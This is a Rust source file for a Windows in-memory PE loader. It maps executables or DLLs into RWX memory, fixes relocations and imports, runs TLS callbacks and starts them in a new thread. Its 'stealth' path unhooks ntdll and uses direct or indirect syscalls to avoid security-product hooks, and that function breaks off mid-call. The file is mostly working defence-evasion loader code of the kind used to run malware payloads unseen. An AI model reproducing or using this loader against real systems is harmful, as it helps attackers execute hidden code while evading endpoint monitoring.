#![allow(non_snake_case)]

use std::ffi::{c_void, CString};
use windows::{
    Win32::{
        Foundation::{CloseHandle, FreeLibrary, HANDLE, HMODULE},
        System::{
            LibraryLoader::{GetProcAddress, LoadLibraryA},
            Memory::{
                VirtualAlloc, VirtualProtect, MEM_COMMIT, MEM_RESERVE, PAGE_EXECUTE_READ,
                PAGE_EXECUTE_READWRITE, PAGE_PROTECTION_FLAGS, PAGE_READONLY, PAGE_READWRITE,
            },
            Threading::{CreateThread, INFINITE, WaitForSingleObject},
        },
    },
    core::PCSTR,
};

use crate::logger::{log_debug, log_info, log_ok, log_stealth, log_warn};
use crate::pe_structures::*;

#[cfg(all(windows, target_arch = "x86_64"))]
use crate::syscalls::{
    find_syscall_gadget, nt_allocate_virtual_memory, nt_create_thread_ex, nt_write_virtual_memory,
    unhook_ntdll,
};

pub struct X86PeLoader {
    pub raw_bytes: Vec<u8>,
    pub dos_header: IMAGE_DOS_HEADER,
    pub file_header: IMAGE_FILE_HEADER,
    pub optional_header: IMAGE_OPTIONAL_HEADER32,
    pub sections: Vec<IMAGE_SECTION_HEADER>,
}

impl X86PeLoader {
    pub fn new(bytes: Vec<u8>) -> Result<Self, String> {
        unsafe {
            let data = bytes.as_ptr();
            let dos: IMAGE_DOS_HEADER = read_struct(data, 0);
            if dos.e_magic != 0x5A4D {
                return Err("Invalid DOS signature (not MZ)".to_string());
            }

            let nt_offset = dos.e_lfanew as usize;
            let file_hdr: IMAGE_FILE_HEADER = read_struct(data, nt_offset + 4);
            let opt_hdr: IMAGE_OPTIONAL_HEADER32 =
                read_struct(data, nt_offset + 4 + std::mem::size_of::<IMAGE_FILE_HEADER>());
            let sections_offset = nt_offset
                + 4
                + std::mem::size_of::<IMAGE_FILE_HEADER>()
                + std::mem::size_of::<IMAGE_OPTIONAL_HEADER32>();

            let mut sections = Vec::new();
            for i in 0..file_hdr.number_of_sections as usize {
                let sec: IMAGE_SECTION_HEADER = read_struct(
                    data,
                    sections_offset + i * std::mem::size_of::<IMAGE_SECTION_HEADER>(),
                );
                sections.push(sec);
            }

            Ok(Self {
                raw_bytes: bytes,
                dos_header: dos,
                file_header: file_hdr,
                optional_header: opt_hdr,
                sections,
            })
        }
    }

    pub fn is_32bit(&self) -> bool {
        self.optional_header.magic == 0x010B
    }

    pub fn is_dll(&self) -> bool {
        (self.file_header.characteristics & IMAGE_FILE_DLL) != 0
    }
}

pub struct X64PeLoader {
    pub raw_bytes: Vec<u8>,
    pub dos_header: IMAGE_DOS_HEADER,
    pub file_header: IMAGE_FILE_HEADER,
    pub optional_header32: IMAGE_OPTIONAL_HEADER32,
    pub optional_header64: IMAGE_OPTIONAL_HEADER64,
    pub sections: Vec<IMAGE_SECTION_HEADER>,
}

impl X64PeLoader {
    pub fn new(bytes: Vec<u8>) -> Result<Self, String> {
        unsafe {
            let data = bytes.as_ptr();

            let dos: IMAGE_DOS_HEADER = read_struct(data, 0);
            if dos.e_magic != 0x5A4D {
                return Err("Invalid DOS signature (not MZ)".to_string());
            }

            let nt_offset = dos.e_lfanew as usize;
            let file_hdr: IMAGE_FILE_HEADER = read_struct(data, nt_offset + 4);
            let opt_offset = nt_offset + 4 + std::mem::size_of::<IMAGE_FILE_HEADER>();
            let is_32bit = (file_hdr.characteristics & IMAGE_FILE_32BIT_MACHINE) != 0;

            let opt32: IMAGE_OPTIONAL_HEADER32 = if is_32bit {
                read_struct(data, opt_offset)
            } else {
                Default::default()
            };

            let opt64: IMAGE_OPTIONAL_HEADER64 = if !is_32bit {
                read_struct(data, opt_offset)
            } else {
                Default::default()
            };

            let sections_offset = opt_offset
                + if is_32bit {
                    std::mem::size_of::<IMAGE_OPTIONAL_HEADER32>()
                } else {
                    std::mem::size_of::<IMAGE_OPTIONAL_HEADER64>()
                };

            let mut sections = Vec::new();
            for i in 0..file_hdr.number_of_sections as usize {
                let sec: IMAGE_SECTION_HEADER = read_struct(
                    data,
                    sections_offset + i * std::mem::size_of::<IMAGE_SECTION_HEADER>(),
                );
                sections.push(sec);
            }

            Ok(Self {
                raw_bytes: bytes,
                dos_header: dos,
                file_header: file_hdr,
                optional_header32: opt32,
                optional_header64: opt64,
                sections,
            })
        }
    }

    pub fn is_32bit_header(&self) -> bool {
        (self.file_header.characteristics & IMAGE_FILE_32BIT_MACHINE) != 0
    }

    pub fn is_dll(&self) -> bool {
        (self.file_header.characteristics & IMAGE_FILE_DLL) != 0
    }
}

type TlsCallback = unsafe extern "system" fn(*mut c_void, u32, *mut c_void);
type DllMainFn = unsafe extern "system" fn(*mut c_void, u32, *mut c_void) -> u32;
type RtlAddFunctionTableFn = unsafe extern "system" fn(*const RUNTIME_FUNCTION, u32, u64) -> u8;
type RtlDeleteFunctionTableFn = unsafe extern "system" fn(*const RUNTIME_FUNCTION) -> u8;

struct DllStartArgs {
    entry: usize,
    base: usize,
}

struct ExceptionTable {
    delete: RtlDeleteFunctionTableFn,
    table: *const RUNTIME_FUNCTION,
}

unsafe extern "system" fn dll_thread_proc(param: *mut c_void) -> u32 {
    let args = Box::from_raw(param as *mut DllStartArgs);
    let entry: DllMainFn = std::mem::transmute(args.entry);
    entry(
        args.base as *mut c_void,
        DLL_PROCESS_ATTACH,
        std::ptr::null_mut(),
    )
}

fn section_protection(characteristics: u32) -> PAGE_PROTECTION_FLAGS {
    let exec = (characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
    let write = (characteristics & IMAGE_SCN_MEM_WRITE) != 0;
    match (exec, write) {
        (true, true) => PAGE_EXECUTE_READWRITE,
        (true, false) => PAGE_EXECUTE_READ,
        (false, true) => PAGE_READWRITE,
        (false, false) => PAGE_READONLY,
    }
}

unsafe fn run_tls_callbacks_x86(base: *mut u8, tls_rva: u32, tls_size: u32) {
    if tls_rva == 0 || tls_size == 0 {
        return;
    }

    let tls_dir = base.add(tls_rva as usize) as *const IMAGE_TLS_DIRECTORY32;
    let callbacks_va = (*tls_dir).address_of_callbacks as usize;
    if callbacks_va == 0 {
        return;
    }

    log_info("TLS callbacks (x86)");
    let mut idx = 0usize;
    loop {
        let cb_ptr = *(callbacks_va as *const u32).add(idx);
        if cb_ptr == 0 {
            break;
        }
        let cb: TlsCallback = std::mem::transmute(cb_ptr as usize);
        cb(base as *mut _, DLL_PROCESS_ATTACH, std::ptr::null_mut());
        log_ok(&format!("TLS callback #{} at {:#X}", idx, cb_ptr));
        idx += 1;
    }
}

unsafe fn run_tls_callbacks_x64(base: *mut u8, tls_rva: u32, tls_size: u32) {
    if tls_rva == 0 || tls_size == 0 {
        return;
    }

    let tls_dir = base.add(tls_rva as usize) as *const IMAGE_TLS_DIRECTORY64;
    let callbacks_va = (*tls_dir).address_of_callbacks as usize;
    if callbacks_va == 0 {
        return;
    }

    log_info("TLS callbacks (x64)");
    let mut idx = 0usize;
    loop {
        let cb_ptr = *(callbacks_va as *const u64).add(idx);
        if cb_ptr == 0 {
            break;
        }
        let cb: TlsCallback = std::mem::transmute(cb_ptr as usize);
        cb(base as *mut _, DLL_PROCESS_ATTACH, std::ptr::null_mut());
        log_ok(&format!("TLS callback #{} at {:#X}", idx, cb_ptr));
        idx += 1;
    }
}

unsafe fn resolve_forwarder(forwarder_str: &str) -> Option<usize> {
    let dot = forwarder_str.rfind('.')?;
    let dll_part = &forwarder_str[..dot];
    let func_part = &forwarder_str[dot + 1..];

    let dll_name = if dll_part.to_ascii_lowercase().ends_with(".dll") {
        dll_part.to_string()
    } else {
        format!("{}.dll", dll_part)
    };

    let dll_cstr = CString::new(dll_name.clone()).ok()?;
    let h_mod = LoadLibraryA(PCSTR(dll_cstr.as_ptr() as *const u8)).ok()?;

    let addr = if let Some(ordinal_str) = func_part.strip_prefix('#') {
        let ordinal: u16 = ordinal_str.parse().ok()?;
        GetProcAddress(h_mod, PCSTR(ordinal as usize as *const u8))
    } else {
        let func_cstr = CString::new(func_part.to_string()).ok()?;
        GetProcAddress(h_mod, PCSTR(func_cstr.as_ptr() as *const u8))
    };

    let _ = FreeLibrary(HMODULE(h_mod.0));

    addr.map(|a| a as usize)
}

unsafe fn dump_exports(base: *mut u8, exp_rva: u32, exp_size: u32) {
    if exp_rva == 0 || exp_size == 0 {
        return;
    }

    log_debug(&format!(
        "Export directory RVA: {:#X}, size: {:#X}",
        exp_rva, exp_size
    ));

    let exp_dir = base.add(exp_rva as usize) as *const IMAGE_EXPORT_DIRECTORY;
    let num_funcs = (*exp_dir).number_of_functions as usize;
    let num_names = (*exp_dir).number_of_names as usize;
    let addr_funcs = base.add((*exp_dir).address_of_functions as usize) as *mut u32;
    let addr_names = base.add((*exp_dir).address_of_names as usize) as *const u32;
    let addr_ordinals = base.add((*exp_dir).address_of_name_ordinals as usize) as *const u16;

    let mut forwarded = 0u32;
    for i in 0..num_names {
        let name_rva = *addr_names.add(i) as usize;
        let name = read_ansi_string(base.add(name_rva));
        let ord = *addr_ordinals.add(i) as usize;
        if ord >= num_funcs {
            continue;
        }
        let func_rva = *addr_funcs.add(ord) as u32;

        if func_rva >= exp_rva && func_rva < exp_rva + exp_size {
            let fwd_ptr = base.add(func_rva as usize);
            if let Some(fwd) = c_str_from_ptr(fwd_ptr) {
                match resolve_forwarder(&fwd) {
                    Some(real) => {
                        log_debug(&format!("{} -> {} => {:#X}", name, fwd, real));
                        if real <= u32::MAX as usize {
                            std::ptr::write_unaligned(addr_funcs.add(ord), real as u32);
                        }
                        forwarded += 1;
                    }
                    None => log_warn(&format!("Forwarder {} could not be resolved", fwd)),
                }
            }
        }
    }

    if forwarded > 0 {
        log_info(&format!("Forwarded exports resolved: {}", forwarded));
    } else {
        log_debug("No forwarder exports detected");
    }
}

unsafe fn dump_exports_x86(base: *mut u8, opt: &IMAGE_OPTIONAL_HEADER32) {
    dump_exports(base, opt.export_table.virtual_address, opt.export_table.size);
}

unsafe fn dump_exports_x64(base: *mut u8, opt: &IMAGE_OPTIONAL_HEADER64) {
    dump_exports(base, opt.export_table.virtual_address, opt.export_table.size);
}

unsafe fn dump_delay_imports(base: *mut u8, rva: u32, size: u32) {
    if rva == 0 || size == 0 {
        log_debug("No delay-load imports");
        return;
    }

    let desc_size = std::mem::size_of::<IMAGE_DELAYLOAD_DESCRIPTOR>();
    let count = size as usize / desc_size;
    for i in 0..count {
        let desc = base.add(rva as usize + i * desc_size) as *const IMAGE_DELAYLOAD_DESCRIPTOR;
        if (*desc).dll_name_rva == 0 {
            break;
        }
        let name = read_ansi_string(base.add((*desc).dll_name_rva as usize));
        log_info(&format!("Delay-load import: {}", name));
    }
}

unsafe fn get_ntdll_proc(name: &str) -> Option<usize> {
    let ntdll = CString::new("ntdll.dll").ok()?;
    let h = LoadLibraryA(PCSTR(ntdll.as_ptr() as *const u8)).ok()?;
    let func = CString::new(name).ok()?;
    let addr = GetProcAddress(h, PCSTR(func.as_ptr() as *const u8));
    let _ = FreeLibrary(HMODULE(h.0));
    addr.map(|a| a as usize)
}

unsafe fn register_exception_table_x64(
    base: *mut u8,
    exception_rva: u32,
    exception_size: u32,
) -> Option<ExceptionTable> {
    if exception_rva == 0 || exception_size == 0 {
        return None;
    }

    let count = exception_size / std::mem::size_of::<RUNTIME_FUNCTION>() as u32;
    if count == 0 {
        return None;
    }

    let add_addr = match get_ntdll_proc("RtlAddFunctionTable") {
        Some(a) => a,
        None => {
            log_warn("RtlAddFunctionTable not found in ntdll");
            return None;
        }
    };
    let delete_addr = get_ntdll_proc("RtlDeleteFunctionTable");

    let add: RtlAddFunctionTableFn = std::mem::transmute(add_addr);
    let table = base.add(exception_rva as usize) as *const RUNTIME_FUNCTION;
    let ok = add(table, count, base as u64);

    if ok == 0 {
        log_warn("RtlAddFunctionTable returned FALSE");
        return None;
    }

    log_ok(&format!("Exception table registered: {} entries", count));

    match delete_addr {
        Some(d) => Some(ExceptionTable {
            delete: std::mem::transmute(d),
            table,
        }),
        None => None,
    }
}

unsafe fn apply_protections_x86(
    base: *mut u8,
    opt: &IMAGE_OPTIONAL_HEADER32,
    sections: &[IMAGE_SECTION_HEADER],
) {
    let mut old: PAGE_PROTECTION_FLAGS = PAGE_READONLY;
    let _ = VirtualProtect(
        base as *const c_void,
        opt.size_of_headers as usize,
        PAGE_READONLY,
        &mut old,
    );
    for sec in sections {
        if sec.virtual_address == 0 {
            continue;
        }
        let size = sec
            .physical_address_or_virtual_size
            .max(sec.size_of_raw_data) as usize;
        if size == 0 {
            continue;
        }
        let mut old: PAGE_PROTECTION_FLAGS = PAGE_READONLY;
        if VirtualProtect(
            base.add(sec.virtual_address as usize) as *const c_void,
            size,
            section_protection(sec.characteristics),
            &mut old,
        )
        .is_err()
        {
            log_warn(&format!(
                "VirtualProtect failed for section {}",
                sec.name_str()
            ));
        }
    }
}

unsafe fn apply_protections_x64(
    base: *mut u8,
    opt: &IMAGE_OPTIONAL_HEADER64,
    sections: &[IMAGE_SECTION_HEADER],
) {
    let mut old: PAGE_PROTECTION_FLAGS = PAGE_READONLY;
    let _ = VirtualProtect(
        base as *const c_void,
        opt.size_of_headers as usize,
        PAGE_READONLY,
        &mut old,
    );
    for sec in sections {
        if sec.virtual_address == 0 {
            continue;
        }
        let size = sec
            .physical_address_or_virtual_size
            .max(sec.size_of_raw_data) as usize;
        if size == 0 {
            continue;
        }
        let mut old: PAGE_PROTECTION_FLAGS = PAGE_READONLY;
        if VirtualProtect(
            base.add(sec.virtual_address as usize) as *const c_void,
            size,
            section_protection(sec.characteristics),
            &mut old,
        )
        .is_err()
        {
            log_warn(&format!(
                "VirtualProtect failed for section {}",
                sec.name_str()
            ));
        }
    }
}

pub fn load_x86(pe: &X86PeLoader, detach: bool) -> Result<(), String> {
    unsafe {
        let opt = &pe.optional_header;
        let image_base = VirtualAlloc(
            None,
            opt.size_of_image as usize,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        );

        if image_base.is_null() {
            return Err("VirtualAlloc() failed".to_string());
        }

        let size_of_image = opt.size_of_image;
        log_ok(&format!(
            "Allocated {:#X} bytes at {:#X}",
            size_of_image, image_base as usize
        ));

        let base = image_base as *mut u8;
        let raw = pe.raw_bytes.as_ptr();

        std::ptr::copy_nonoverlapping(raw, base, opt.size_of_headers as usize);

        for sec in &pe.sections {
            if sec.size_of_raw_data == 0 {
                continue;
            }
            let dest = base.add(sec.virtual_address as usize);
            std::ptr::copy_nonoverlapping(
                raw.add(sec.pointer_to_raw_data as usize),
                dest,
                sec.size_of_raw_data as usize,
            );

            log_debug(&format!(
                "Section {:>8} copied to {:#X}",
                sec.name_str(),
                dest as usize
            ));
        }

        let delta = image_base as i64 - opt.image_base as i64;
        if delta != 0 {
            let reloc_dir = &opt.base_relocation_table;
            if reloc_dir.size == 0 {
                return Err("Relocation table size is zero".to_string());
            }

            let reloc_base = base.add(reloc_dir.virtual_address as usize);
            let mut offset: usize = 0;

            loop {
                let block: IMAGE_BASE_RELOCATION = read_struct(reloc_base, offset);
                if block.size_of_block == 0 {
                    break;
                }

                let count = ((block.size_of_block - 8) / 2) as usize;
                let fixup_base = base.add(block.virtual_address as usize);

                for i in 0..count {
                    let value =
                        std::ptr::read_unaligned(reloc_base.add(offset + 8 + i * 2) as *const u16);

                    let reloc_type = value >> 12;
                    let rva = (value & 0xFFF) as usize;

                    match reloc_type {
                        IMAGE_REL_BASED_ABSOLUTE => {}
                        IMAGE_REL_BASED_HIGH => {
                            let patch = fixup_base.add(rva) as *mut u16;
                            let original = std::ptr::read_unaligned(patch);
                            let high = ((delta >> 16) as u16).wrapping_add(original);
                            std::ptr::write_unaligned(patch, high);
                        }
                        IMAGE_REL_BASED_LOW => {
                            let patch = fixup_base.add(rva) as *mut u16;
                            let original = std::ptr::read_unaligned(patch);
                            let low = (delta as u16).wrapping_add(original);
                            std::ptr::write_unaligned(patch, low);
                        }
                        IMAGE_REL_BASED_HIGHLOW => {
                            let patch = fixup_base.add(rva) as *mut i32;
                            let original = std::ptr::read_unaligned(patch);
                            std::ptr::write_unaligned(patch, original.wrapping_add(delta as i32));
                        }
                        _ => {}
                    }
                }

                offset += block.size_of_block as usize;
            }
        }

        let import_dir = &opt.import_table;
        if import_dir.size == 0 {
            return Err("Import table size is zero".to_string());
        }

        let desc_size = std::mem::size_of::<IMAGE_IMPORT_DESCRIPTOR>();
        let mut desc_ptr =
            base.add(import_dir.virtual_address as usize) as *const IMAGE_IMPORT_DESCRIPTOR;

        loop {
            let desc: IMAGE_IMPORT_DESCRIPTOR = std::ptr::read_unaligned(desc_ptr);
            if desc.name == 0 {
                break;
            }

            let ptr_dll_name = base.add(desc.name as usize);
            let dll_name = read_ansi_string(ptr_dll_name);
            log_debug(&format!("DLL: {}", dll_name));

            let dll_cstr = CString::new(dll_name.clone()).map_err(|e| e.to_string())?;
            let h_dll = LoadLibraryA(PCSTR(dll_cstr.as_ptr() as *const u8))
                .map_err(|e| format!("LoadLibrary({}) failed: {}", dll_name, e))?;

            let mut thunk_ref = base.add(if desc.original_first_thunk != 0 {
                desc.original_first_thunk as usize
            } else {
                desc.first_thunk as usize
            }) as *const u32;

            let mut func_ref = base.add(desc.first_thunk as usize) as *mut u32;
            loop {
                let thunk_data = std::ptr::read_unaligned(thunk_ref);
                if thunk_data == 0 {
                    break;
                }

                let func_addr = if (thunk_data & 0x80000000) != 0 {
                    let ordinal = (thunk_data & 0xFFFF) as usize;
                    GetProcAddress(h_dll, PCSTR(ordinal as *const u8))
                } else {
                    let p_name = base.add(thunk_data as usize + 2);
                    let func_name = read_ansi_string(p_name);
                    let func_cstr = CString::new(func_name).map_err(|e| e.to_string())?;
                    GetProcAddress(h_dll, PCSTR(func_cstr.as_ptr() as *const u8))
                };

                if let Some(addr) = func_addr {
                    std::ptr::write_unaligned(func_ref, addr as usize as u32);
                }

                thunk_ref = thunk_ref.add(1);
                func_ref = func_ref.add(1);
            }

            desc_ptr = (desc_ptr as *const u8).add(desc_size) as *const IMAGE_IMPORT_DESCRIPTOR;
        }

        dump_exports_x86(base, opt);
        dump_delay_imports(
            base,
            opt.delay_import_descriptor.virtual_address,
            opt.delay_import_descriptor.size,
        );

        if opt.bound_import.size != 0 {
            log_info("Bound import table present (not applied)");
        }

        apply_protections_x86(base, opt, &pe.sections);

        run_tls_callbacks_x86(base, opt.tls_table.virtual_address, opt.tls_table.size);

        let entry = base.add(opt.address_of_entry_point as usize);

        if pe.is_dll() {
            log_ok("DLL image: calling DllMain(DLL_PROCESS_ATTACH)");
            let args = Box::into_raw(Box::new(DllStartArgs {
                entry: entry as usize,
                base: base as usize,
            }));
            let h_thread = CreateThread(
                None,
                0,
                Some(dll_thread_proc),
                Some(args as *const c_void),
                Default::default(),
                None,
            )
            .map_err(|e| format!("CreateThread failed: {}", e))?;

            if detach {
                let _ = CloseHandle(h_thread);
                return Ok(());
            }

            WaitForSingleObject(h_thread, INFINITE);
            let _ = CloseHandle(h_thread);
            return Ok(());
        }

        log_ok("Jump to OEP");
        let h_thread = CreateThread(
            None,
            0,
            Some(std::mem::transmute(entry as *const ())),
            None,
            Default::default(),
            None,
        )
        .map_err(|e| format!("CreateThread failed: {}", e))?;

        if detach {
            let _ = CloseHandle(h_thread);
            return Ok(());
        }

        WaitForSingleObject(h_thread, INFINITE);
        let _ = CloseHandle(h_thread);
        Ok(())
    }
}

pub fn load_x64(pe: &X64PeLoader, detach: bool) -> Result<(), String> {
    unsafe {
        let opt = &pe.optional_header64;
        let raw = pe.raw_bytes.as_ptr();

        let codebase = VirtualAlloc(
            None,
            opt.size_of_image as usize,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        );

        if codebase.is_null() {
            return Err("VirtualAlloc() failed".to_string());
        }

        let base = codebase as *mut u8;
        let size_of_image = opt.size_of_image;
        log_ok(&format!(
            "Allocated {:#X} bytes at {:#X}",
            size_of_image, codebase as usize
        ));

        std::ptr::copy_nonoverlapping(raw, base, opt.size_of_headers as usize);

        log_debug("Copying sections");
        for sec in &pe.sections {
            if sec.size_of_raw_data == 0 {
                continue;
            }
            let dest = base.add(sec.virtual_address as usize);
            std::ptr::copy_nonoverlapping(
                raw.add(sec.pointer_to_raw_data as usize),
                dest,
                sec.size_of_raw_data as usize,
            );

            log_debug(&format!(
                "Section {:>8} copied to {:#X}",
                sec.name_str(),
                dest as usize
            ));
        }

        let delta = codebase as i64 - opt.image_base as i64;
        log_debug(&format!("Delta = {:#X}", delta));

        let reloc_va = opt.base_relocation_table.virtual_address;
        let reloc_size = opt.base_relocation_table.size;
        log_debug(&format!(
            "Relocation table VA: {:#X}, size: {:#X}",
            reloc_va, reloc_size
        ));

        let reloc_table = base.add(reloc_va as usize);
        let base_reloc_size = std::mem::size_of::<IMAGE_BASE_RELOCATION>();

        let mut current_offset: usize = 0;
        let total_reloc_size = reloc_size as usize;

        while current_offset < total_reloc_size {
            let block: IMAGE_BASE_RELOCATION = read_struct(reloc_table, current_offset);
            if block.size_of_block == 0 {
                break;
            }

            let entry_count = (block.size_of_block as usize - base_reloc_size) / 2;
            let dest = base.add(block.virtual_address as usize);

            log_debug(&format!("Relocation block: {} entries", entry_count));

            for i in 0..entry_count {
                let value = std::ptr::read_unaligned(
                    reloc_table.add(current_offset + base_reloc_size + i * 2) as *const u16,
                );
                let reloc_type = value >> 12;
                let fixup = (value & 0xFFF) as usize;

                match reloc_type {
                    IMAGE_REL_BASED_ABSOLUTE => {}
                    IMAGE_REL_BASED_DIR64 => {
                        let patch = dest.add(fixup) as *mut i64;
                        let original = std::ptr::read_unaligned(patch);
                        std::ptr::write_unaligned(patch, original.wrapping_add(delta));
                    }
                    _ => {}
                }
            }

            current_offset += block.size_of_block as usize;
        }

        let import_rva = opt.import_table.virtual_address as usize;
        let desc_size = std::mem::size_of::<IMAGE_IMPORT_DESCRIPTOR>();
        let mut j = 0usize;

        loop {
            let desc: IMAGE_IMPORT_DESCRIPTOR = read_struct(base, import_rva + j * desc_size);

            if desc.name == 0 {
                break;
            }

            let dll_name = read_ansi_string(base.add(desc.name as usize));
            log_debug(&format!("DLL: {}", dll_name));

            let dll_cstr = CString::new(dll_name.clone()).map_err(|e| e.to_string())?;
            let h_dll = LoadLibraryA(PCSTR(dll_cstr.as_ptr() as *const u8))
                .map_err(|e| format!("LoadLibrary({}) failed: {}", dll_name, e))?;

            let int_rva = if desc.original_first_thunk != 0 {
                desc.original_first_thunk as usize
            } else {
                desc.first_thunk as usize
            };
            let iat_rva = desc.first_thunk as usize;

            let mut k = 0usize;
            loop {
                let thunk = std::ptr::read_unaligned(base.add(int_rva + k * 8) as *const u64);
                if thunk == 0 {
                    break;
                }

                let func_addr = if (thunk & (1u64 << 63)) != 0 {
                    let ordinal = (thunk & 0xFFFF) as usize;
                    GetProcAddress(h_dll, PCSTR(ordinal as *const u8))
                } else {
                    let name_ptr = base.add((thunk & 0x7FFF_FFFF_FFFF) as usize + 2);
                    let func_name = read_ansi_string(name_ptr);
                    let func_cstr = CString::new(func_name).map_err(|e| e.to_string())?;
                    GetProcAddress(h_dll, PCSTR(func_cstr.as_ptr() as *const u8))
                };

                if let Some(addr) = func_addr {
                    let iat_entry = base.add(iat_rva + k * 8) as *mut u64;
                    std::ptr::write_unaligned(iat_entry, addr as usize as u64);
                }

                k += 1;
            }

            j += 1;
        }

        dump_exports_x64(base, opt);
        dump_delay_imports(
            base,
            opt.delay_import_descriptor.virtual_address,
            opt.delay_import_descriptor.size,
        );

        if opt.bound_import.size != 0 {
            log_info("Bound import table present (not applied)");
        }

        let exception_table = register_exception_table_x64(
            base,
            opt.exception_table.virtual_address,
            opt.exception_table.size,
        );

        apply_protections_x64(base, opt, &pe.sections);

        run_tls_callbacks_x64(base, opt.tls_table.virtual_address, opt.tls_table.size);

        let entry = base.add(opt.address_of_entry_point as usize);

        let h_thread = if pe.is_dll() {
            log_ok("DLL image: calling DllMain(DLL_PROCESS_ATTACH)");
            let args = Box::into_raw(Box::new(DllStartArgs {
                entry: entry as usize,
                base: base as usize,
            }));
            CreateThread(
                None,
                0,
                Some(dll_thread_proc),
                Some(args as *const c_void),
                Default::default(),
                None,
            )
            .map_err(|e| format!("CreateThread failed: {}", e))?
        } else {
            log_ok("Jump to OEP");
            CreateThread(
                None,
                0,
                Some(std::mem::transmute(entry as *const ())),
                None,
                Default::default(),
                None,
            )
            .map_err(|e| format!("CreateThread failed: {}", e))?
        };

        if detach {
            let _ = CloseHandle(h_thread);
            return Ok(());
        }

        WaitForSingleObject(h_thread, INFINITE);
        let _ = CloseHandle(h_thread);

        if let Some(t) = exception_table {
            (t.delete)(t.table);
            log_debug("Exception table unregistered");
        }

        Ok(())
    }
}

#[cfg(all(windows, target_arch = "x86_64"))]
pub fn load_x64_stealth(
    pe: &X64PeLoader,
    unhook: bool,
    indirect: bool,
    detach: bool,
) -> Result<(), String> {
    unsafe {
        let opt = &pe.optional_header64;
        let raw = pe.raw_bytes.as_ptr();

        log_stealth("Entering stealth syscall path");

        if unhook {
            unhook_ntdll();
        }

        let gadget = if indirect {
            match find_syscall_gadget() {
                Some(g) => Some(g),
                None => {
                    log_warn("Indirect requested but no gadget found; falling back to direct syscall");
                    None
                }
            }
        } else {
            None
        };

        let mut base_addr: *mut c_void = std::ptr::null_mut();
        let mut region_size = opt.size_of_image as usize;

        log_stealth("NtAllocateVirtualMemory (manual syscall)");
        let status = nt_allocate_virtual_memory(
            -1isize as *mut c_void,
            &mut base_addr,
            0,
            &mut region_size,
            (MEM_COMMIT | MEM_RESERVE).0,
            PAGE_EXECUTE_READWRITE.0,
            gadget,
        );

        if status < 0 {
            return Err(format!("NtAllocateVirtualMemory failed: {:#X}", status));
        }

        let base = base_addr as *mut u8;
        log_stealth(&format!("Allocated at {:#X}", base as usize));

        log_stealth("Copying headers and sections via NtWriteVirtualMemory");
        let mut written: usize = 0;
        let status = nt_write_virtual_memory(
            -1isize as *mut c_void,
            base as *mut c_void,
            raw as *const c_void,
            opt.size_of_headers as usize,
            &mut written,
            gadget,
        );

        if status < 0 {
            return Err(format!("NtWriteVirtualMemory(headers) failed: {:#X}", status));
        }

        for sec in &pe.sections {
            if sec.size_of_raw_data == 0 {
                continue;
            }
            let dest = base.add(sec.virtual_address as usize);
            let src = raw.add(sec.pointer_to_raw_data as usize);
            let mut written: usize = 0;

            let status = nt_write_virtual_memory(
                -1isize as *mut c_void,
                dest as *mut c_void,
                src as *const c_void,
                sec.size_of_raw_data as usize,
                &mut written,
                gadget,
            );

            if status < 0 {
                return Err(format!(
                    "NtWriteVirtualMemory({}) failed: {:#X}",
                    sec.name_str(),
                    status
                ));
            }

            log_debug(&format!("Section {:>8} copied", sec.name_str()));
        }

        let delta = base as i64 - opt.image_base as i64;
        if delta != 0 {
            let reloc_dir = &opt.base_relocation_table;
            if reloc_dir.size == 0 {
                return Err("Relocation table missing".to_string());
            }

            let reloc_base = base.add(reloc_dir.virtual_address as usize);
            let mut offset: usize = 0;

            loop {
                let block: IMAGE_BASE_RELOCATION = read_struct(reloc_base, offset);
                if block.size_of_block == 0 {
                    break;
                }

                let count = ((block.size_of_block - 8) / 2) as usize;
                let fixup_base = base.add(block.virtual_address as usize);

                for i in 0..count {
                    let value =
                        std::ptr::read_unaligned(reloc_base.add(offset + 8 + i * 2) as *const u16);

                    let reloc_type = value >> 12;
                    let rva = (value & 0xFFF) as usize;

                    if reloc_type == IMAGE_REL_BASED_DIR64 {
                        let patch = fixup_base.add(rva) as *mut i64;
                        let original = std::ptr::read_unaligned(patch);
                        std::ptr::write_unaligned(patch, original.wrapping_add(delta));
                    }
                }

                offset += block.size_of_block as usize;
            }
        }

        let import_rva = opt.import_table.virtual_address as usize;
        let desc_size = std::mem::size_of::<IMAGE_IMPORT_DESCRIPTOR>();
        let mut j = 0usize;

        loop {
            let desc: IMAGE_IMPORT_DESCRIPTOR = read_struct(base, import_rva + j * desc_size);
            if desc.name == 0 {
                break;
            }

            let dll_name = read_ansi_string(base.add(desc.name as usize));
            log_debug(&format!("DLL: {}", dll_name));

            let dll_cstr = CString::new(dll_name.clone()).map_err(|e| e.to_string())?;
            let h_dll = LoadLibraryA(PCSTR(dll_cstr.as_ptr() as *const u8))
                .map_err(|e| format!("LoadLibrary({}) failed: {}", dll_name, e))?;

            let int_rva = if desc.original_first_thunk != 0 {
                desc.original_first_thunk as usize
            } else {
                desc.first_thunk as usize
            };
            let iat_rva = desc.first_thunk as usize;

            let mut k = 0usize;
            loop {
                let thunk = std::ptr::read_unaligned(base.add(int_rva + k * 8) as *const u64);
                if thunk == 0 {
                    break;
                }

                let func_addr = if (thunk & (1u64 << 63)) != 0 {
                    let ordinal = (thunk & 0xFFFF) as usize;
                    GetProcAddress(h_dll, PCSTR(ordinal as *const u8))
                } else {
                    let name_ptr = base.add((thunk & 0x7FFF_FFFF_FFFF) as usize + 2);
                    let func_name = read_ansi_string(name_ptr);
                    let func_cstr = CString::new(func_name).map_err(|e| e.to_string())?;
                    GetProcAddress(h_dll, PCSTR(func_cstr.as_ptr() as *const u8))
                };

                if let Some(addr) = func_addr {
                    let iat_entry = base.add(iat_rva + k * 8) as *mut u64;
                    std::ptr::write_unaligned(iat_entry, addr as usize as u64);
                }

                k += 1;
            }

            j += 1;
        }

        dump_exports_x64(base, opt);
        dump_delay_imports(
            base,
            opt.delay_import_descriptor.virtual_address,
            opt.delay_import_descriptor.size,
        );

        let exception_table = register_exception_table_x64(
            base,
            opt.exception_table.virtual_address,
            opt.exception_table.size,
        );

        apply_protections_x64(base, opt, &pe.sections);

        run_tls_callbacks_x64(base, opt.tls_table.virtual_address, opt.tls_table.size);

        log_stealth("NtCreateThreadEx (manual syscall)");
        let entry = base.add(opt.address_of_entry_point as usize);
        let mut h_thread: *mut c_void = std::ptr::null_mut();

        let status = nt_create_thread_ex(
